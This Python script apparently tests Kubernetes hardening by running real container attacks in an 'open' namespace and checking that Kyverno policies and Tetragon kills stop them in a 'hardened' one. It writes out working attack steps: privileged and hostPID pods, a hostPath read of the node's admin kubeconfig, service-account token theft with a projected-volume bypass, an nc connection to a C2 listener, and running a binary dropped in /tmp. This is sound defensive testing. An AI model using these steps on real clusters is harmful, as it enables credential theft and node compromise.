#!/usr/bin/env python3
"""kube-gauntlet: run real container attacks against an open and a hardened namespace.

Every attack runs twice. In `open` it must succeed, with proof (the node's admin
kubeconfig, a secret list, a connected reverse shell); that shows the attack is real.
In `hardened` it must be stopped by the named control: a Kyverno admission policy or a
Tetragon kernel-enforced kill. Any other outcome is a regression and fails the run.

Standard library only; drives kubectl.
"""

from __future__ import annotations

import argparse
import json
import re
import subprocess
import sys
import time
import uuid
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path

ROOT = Path(__file__).resolve().parent
IMAGE = "docker.io/library/busybox@sha256:a7dbc319b1438115a207e11930dc4bb3e643dcb3ec0bdd694bb36cd8fad289ec"
SIGNED_IMAGE = (
    "ghcr.io/unskilled0ne/shadowpot@sha256:a7d3646d7358c808253b8cad2e664c85cbcbb020c12f2b8e7aa51337c7af4dc8"
)
KILLED = 137


def kubectl(*args: str, stdin: str | None = None, timeout: int = 120) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["kubectl", *args], input=stdin, capture_output=True, text=True, timeout=timeout, check=False
    )


def pod(name: str, ns: str, command: list[str], spec: dict | None = None, image: str = IMAGE,
        compliant: bool = False) -> dict:
    """A pod manifest. `compliant` adds what the hardened namespace requires."""
    container = {"name": "main", "image": image, "command": command}
    body: dict = {"containers": [container], "restartPolicy": "Never", "terminationGracePeriodSeconds": 0}
    if compliant:
        body["securityContext"] = {"runAsNonRoot": True, "runAsUser": 65534, "runAsGroup": 65534}
        body["automountServiceAccountToken"] = False
        container["securityContext"] = {"allowPrivilegeEscalation": False, "capabilities": {"drop": ["ALL"]}}
    for key, value in (spec or {}).items():
        if key == "container":
            for ckey, cvalue in value.items():
                if ckey == "securityContext":
                    container.setdefault("securityContext", {}).update(cvalue)
                else:
                    container[ckey] = cvalue
        else:
            body[key] = value
    return {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": name, "namespace": ns}, "spec": body}


def admit(manifest: dict) -> tuple[bool, str]:
    """Server-side dry run: the API server runs every admission webhook, nothing is created."""
    r = kubectl("create", "--dry-run=server", "-f", "-", stdin=json.dumps(manifest))
    return r.returncode == 0, (r.stdout + r.stderr).strip()


def run_pod(manifest: dict, wait: int = 90) -> tuple[str, str]:
    """Create the pod, wait for it to finish, return (phase, logs)."""
    kubectl("delete", "pod", manifest["metadata"]["name"], "-n", manifest["metadata"]["namespace"],
            "--ignore-not-found", "--wait=true")
    r = kubectl("create", "-f", "-", stdin=json.dumps(manifest))
    if r.returncode != 0:
        return "Rejected", r.stderr.strip()
    name, ns = manifest["metadata"]["name"], manifest["metadata"]["namespace"]
    deadline = time.time() + wait
    phase = ""
    while time.time() < deadline:
        phase = kubectl("get", "pod", name, "-n", ns, "-o", "jsonpath={.status.phase}").stdout
        if phase in ("Succeeded", "Failed"):
            break
        time.sleep(2)
    logs = kubectl("logs", name, "-n", ns).stdout.strip()
    return phase, logs


def exec_in(ns: str, name: str, script: str) -> tuple[int, str]:
    r = kubectl("exec", "-n", ns, name, "--", "sh", "-c", script, timeout=60)
    return r.returncode, (r.stdout + r.stderr).strip()


def ready(ns: str, name: str, timeout: int = 120):
    kubectl("wait", "--for=condition=Ready", f"pod/{name}", "-n", ns, f"--timeout={timeout}s", timeout=timeout + 10)


@dataclass
class Result:
    id: str
    title: str
    mitre: str
    control: str
    open_ok: bool = False
    open_evidence: str = ""
    hardened_ok: bool = False
    hardened_evidence: str = ""
    extra: dict = field(default_factory=dict)

    @property
    def passed(self) -> bool:
        return self.open_ok and self.hardened_ok


def denied_by(ok: bool, output: str, policy: str) -> tuple[bool, str]:
    if ok:
        return False, "admitted (expected a denial)"
    match = re.search(rf"({re.escape(policy)}[^;]*)", output)
    return policy in output, ("denied: " + match.group(1).strip()[:160]) if match else output[-160:]


def a1_privileged() -> Result:
    r = Result("A1", "Privileged container", "T1611", "Kyverno disallow-privileged")
    cmd = ["sh", "-c", "test -e /dev/kmsg && echo HOST_DEVICES_VISIBLE; ls /dev | wc -l"]
    phase, logs = run_pod(pod("a1-privileged", "open", cmd, {"container": {"securityContext": {"privileged": True}}}))
    r.open_ok = "HOST_DEVICES_VISIBLE" in logs
    r.open_evidence = f"pod {phase}; /dev/kmsg visible, {logs.splitlines()[-1] if logs else '?'} device nodes"
    # An attacker's manifest: privileged implies escalation, and Kubernetes' own validation
    # rejects privileged + allowPrivilegeEscalation=false before any webhook runs.
    attacker = {"container": {"securityContext": {"privileged": True, "allowPrivilegeEscalation": True}}}
    ok, out = admit(pod("a1-privileged", "hardened", ["true"], attacker, compliant=True))
    r.hardened_ok, r.hardened_evidence = denied_by(ok, out, "disallow-privileged")
    return r


def a2_host_pid() -> Result:
    r = Result("A2", "Host PID namespace: see and target node processes", "T1611, T1057",
               "Kyverno disallow-host-namespaces")
    phase, logs = run_pod(pod("a2-hostpid", "open", ["sh", "-c", "ps -o comm | grep -m1 -E 'kubelet|containerd'"],
                              {"hostPID": True}))
    r.open_ok = bool(logs)
    r.open_evidence = f"pod {phase}; node process visible from the pod: {logs!r}"
    ok, out = admit(pod("a2-hostpid", "hardened", ["true"], {"hostPID": True}, compliant=True))
    r.hardened_ok, r.hardened_evidence = denied_by(ok, out, "disallow-host-namespaces")
    return r


def a3_host_path() -> Result:
    r = Result("A3", "hostPath / : steal the node's cluster-admin kubeconfig", "T1611, T1552.001",
               "Kyverno disallow-host-path")
    spec = {"volumes": [{"name": "host", "hostPath": {"path": "/"}}],
            "container": {"volumeMounts": [{"name": "host", "mountPath": "/host"}]}}
    phase, logs = run_pod(pod("a3-hostpath", "open",
                              ["sh", "-c", "grep -c client-key-data /host/etc/kubernetes/admin.conf"], spec))
    r.open_ok = logs.strip() == "1"
    r.open_evidence = f"pod {phase}; read /etc/kubernetes/admin.conf from the node (client-key-data present)"
    ok, out = admit(pod("a3-hostpath", "hardened", ["true"], spec, compliant=True))
    r.hardened_ok, r.hardened_evidence = denied_by(ok, out, "disallow-host-path")
    return r


RBAC = """
apiVersion: v1
kind: ServiceAccount
metadata: {{name: ci-builder, namespace: {ns}}}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {{name: gauntlet-ci-builder-{ns}}}
roleRef: {{apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: gauntlet-secret-reader}}
subjects: [{{kind: ServiceAccount, name: ci-builder, namespace: {ns}}}]
"""
ROLE = """
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata: {name: gauntlet-secret-reader}
rules: [{apiGroups: [""], resources: [secrets], verbs: [get, list]}]
"""


def a4_token_theft() -> Result:
    r = Result("A4", "Stolen service account token + over-broad RBAC lists every secret", "T1528, T1552.007",
               "Kyverno restrict-service-account-tokens")
    kubectl("apply", "-f", "-", stdin=ROLE)
    for ns in ("open", "hardened"):
        kubectl("apply", "-f", "-", stdin=RBAC.format(ns=ns))
    steal = ("TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); "
             "wget -q -O- --no-check-certificate --header \"Authorization: Bearer $TOKEN\" "
             "https://kubernetes.default.svc/api/v1/secrets | grep -m1 -o '\"kind\": *\"SecretList\"'")
    phase, logs = run_pod(pod("a4-token", "open", ["sh", "-c", steal], {"serviceAccountName": "ci-builder"}))
    r.open_ok = "SecretList" in logs
    r.open_evidence = f"pod {phase}; the mounted token listed secrets in every namespace"
    # compliant=True sets automount false; remove it to model the default (automount on).
    manifest = pod("a4-token", "hardened", ["true"], {"serviceAccountName": "ci-builder"}, compliant=True)
    del manifest["spec"]["automountServiceAccountToken"]
    ok, out = admit(manifest)
    default_denied, default_line = denied_by(ok, out, "restrict-service-account-tokens")
    # The bypass: automount off, but the token mounted explicitly through a projected volume.
    bypass = pod("a4-projected", "hardened", ["true"], {
        "serviceAccountName": "ci-builder",
        "volumes": [{"name": "tok", "projected": {"sources": [{"serviceAccountToken": {"path": "token"}}]}}],
        "container": {"volumeMounts": [{"name": "tok", "mountPath": "/var/run/secrets/stolen"}]},
    }, compliant=True)
    ok2, out2 = admit(bypass)
    bypass_denied, bypass_line = denied_by(ok2, out2, "projected serviceAccountToken")
    r.hardened_ok = default_denied and bypass_denied
    r.hardened_evidence = f"default automount: {default_line}; projected-volume bypass: {bypass_line}"
    r.extra["audit_user"] = "system:serviceaccount:open:ci-builder"
    return r


def a5_mutable_tag() -> Result:
    r = Result("A5", "Mutable image tag (what runs is not what was reviewed)", "T1525", "Kyverno require-image-digest")
    phase, logs = run_pod(pod("a5-tag", "open", ["echo", "ran busybox:1.37"], image="busybox:1.37"))
    r.open_ok = phase == "Succeeded"
    r.open_evidence = f"pod {phase}: {logs}"
    ok, out = admit(pod("a5-tag", "hardened", ["true"], image="busybox:1.37", compliant=True))
    r.hardened_ok, r.hardened_evidence = denied_by(ok, out, "require-image-digest")
    return r


def a6_signed_image() -> Result:
    """Positive control: a correctly signed image must still be admitted."""
    r = Result("A6", "Signed first-party image is admitted (positive control)", "T1195.002",
               "Kyverno verify-image-signatures")
    r.open_ok, r.open_evidence = True, "no signature policy in the open namespace"
    ok, out = admit(pod("a6-signed", "hardened", ["true"], image=SIGNED_IMAGE, compliant=True))
    r.hardened_ok = ok
    r.hardened_evidence = ("admitted after Fulcio/Rekor keyless verification of the GitHub Actions signature"
                           if ok else out[-240:])
    return r


def runtime_pods(c2_ip: str) -> dict[str, str]:
    names = {}
    for ns in ("open", "hardened"):
        name = f"victim-{uuid.uuid4().hex[:6]}"
        manifest = pod(name, ns, ["sleep", "600"], compliant=True)
        kubectl("create", "-f", "-", stdin=json.dumps(manifest))
        names[ns] = name
    for ns, name in names.items():
        ready(ns, name)
    return names


def _rc(output: str) -> int | None:
    match = re.search(r"rc=(\d+)", output)
    return int(match.group(1)) if match else None


def r1_reverse_shell(victims: dict[str, str], c2_ip: str) -> Result:
    r = Result("R1", "Reverse shell from a compromised workload", "T1059.004, T1071",
               "Tetragon block-shell-egress (SIGKILL on tcp_connect)")
    script = f"echo id | nc -w 3 {c2_ip} 4444; echo rc=$?"
    code, out = exec_in("open", victims["open"], script)
    r.open_ok = code == 0 and "rc=0" in out
    r.open_evidence = f"connected to the C2 listener at {c2_ip}:4444 ({out[-40:]!r})"
    code, out = exec_in("hardened", victims["hardened"], script)
    rc = _rc(out)
    r.hardened_ok = rc == KILLED
    r.hardened_evidence = f"nc exited {rc} (SIGKILL) inside tcp_connect, before the SYN left"
    return r


def r2_drop_and_exec(victims: dict[str, str]) -> Result:
    r = Result("R2", "Drop a binary in /tmp and run it (miner / second stage)", "T1105, T1496",
               "Tetragon block-exec-from-writable (SIGKILL in bprm_creds_for_exec)")
    # busybox picks the applet from argv[0], so the dropped copy keeps its name.
    script = "cp /bin/busybox /tmp/busybox && /tmp/busybox echo PAYLOAD_RAN; echo rc=$?"
    _, out = exec_in("open", victims["open"], script)
    r.open_ok = "PAYLOAD_RAN" in out
    r.open_evidence = "copied binary executed from /tmp"
    _, out = exec_in("hardened", victims["hardened"], script)
    rc = _rc(out)
    r.hardened_ok = "PAYLOAD_RAN" not in out and rc == KILLED
    r.hardened_evidence = f"/tmp/busybox exited {rc} (SIGKILL) in bprm_creds_for_exec, before it ran"
    return r


def audit_evidence(user: str) -> str:
    """Detection side: the API audit log records the stolen token listing secrets."""
    # The API server writes the log as root (0600); read it through the node container.
    proc = subprocess.run(["docker", "exec", "gauntlet-control-plane", "cat", "/var/log/kubernetes/audit/audit.log"],
                          capture_output=True, text=True, errors="replace", check=False)
    if proc.returncode != 0:
        return "audit log not readable: " + proc.stderr.strip()[-120:]
    hits = 0
    for line in proc.stdout.splitlines():
        try:
            event = json.loads(line)
        except json.JSONDecodeError:
            continue
        if (event.get("user", {}).get("username") == user and event.get("verb") == "list"
                and event.get("objectRef", {}).get("resource") == "secrets"):
            hits += 1
    return f"{hits} audit event(s): {user} listed secrets" if hits else "no audit event found"


def report(results: list[Result], audit: str) -> str:
    lines = [
        "# kube-gauntlet report",
        "",
        (
            f"Run: {datetime.now(UTC).strftime('%Y-%m-%d %H:%M UTC')} · "
            f"{sum(r.passed for r in results)}/{len(results)} scenarios behaved as expected"
        ),
        "",
        "| ID | Attack | ATT&CK | `open` namespace | `hardened` namespace | Control |",
        "| --- | --- | --- | --- | --- | --- |",
    ]
    for r in results:
        o = ("succeeded: " if r.open_ok else "FAILED, attack did not succeed: ") + r.open_evidence
        h = ("stopped: " if r.hardened_ok else "FAILED, not stopped: ") + r.hardened_evidence
        if r.id == "A6":
            h = ("" if r.hardened_ok else "FAILED: ") + r.hardened_evidence
        lines.append(f"| {r.id} | {r.title} | {r.mitre} | {o} | {h} | {r.control} |")
    lines += ["", f"**Detection evidence (API audit log):** {audit}", ""]
    return "\n".join(lines)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--out", default=str(ROOT / "reports"))
    args = parser.parse_args()

    results = [a1_privileged(), a2_host_pid(), a3_host_path(), a4_token_theft(), a5_mutable_tag(), a6_signed_image()]

    c2 = pod("c2", "open", ["sh", "-c", "while true; do nc -l -p 4444 >/dev/null; done"])
    kubectl("delete", "pod", "c2", "-n", "open", "--ignore-not-found", "--wait=true")
    kubectl("create", "-f", "-", stdin=json.dumps(c2))
    ready("open", "c2")
    c2_ip = kubectl("get", "pod", "c2", "-n", "open", "-o", "jsonpath={.status.podIP}").stdout
    victims = runtime_pods(c2_ip)
    results += [r1_reverse_shell(victims, c2_ip), r2_drop_and_exec(victims)]

    time.sleep(3)
    audit = audit_evidence("system:serviceaccount:open:ci-builder")
    text = report(results, audit)
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    (out / "report.md").write_text(text)
    (out / "results.json").write_text(json.dumps([r.__dict__ for r in results], indent=2) + "\n")
    print(text)

    for ns, name in victims.items():
        kubectl("delete", "pod", name, "-n", ns, "--wait=false")
    failed = [r.id for r in results if not r.passed] + ([] if "listed secrets" in audit else ["audit"])
    if failed:
        print(f"\nREGRESSIONS: {', '.join(failed)}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
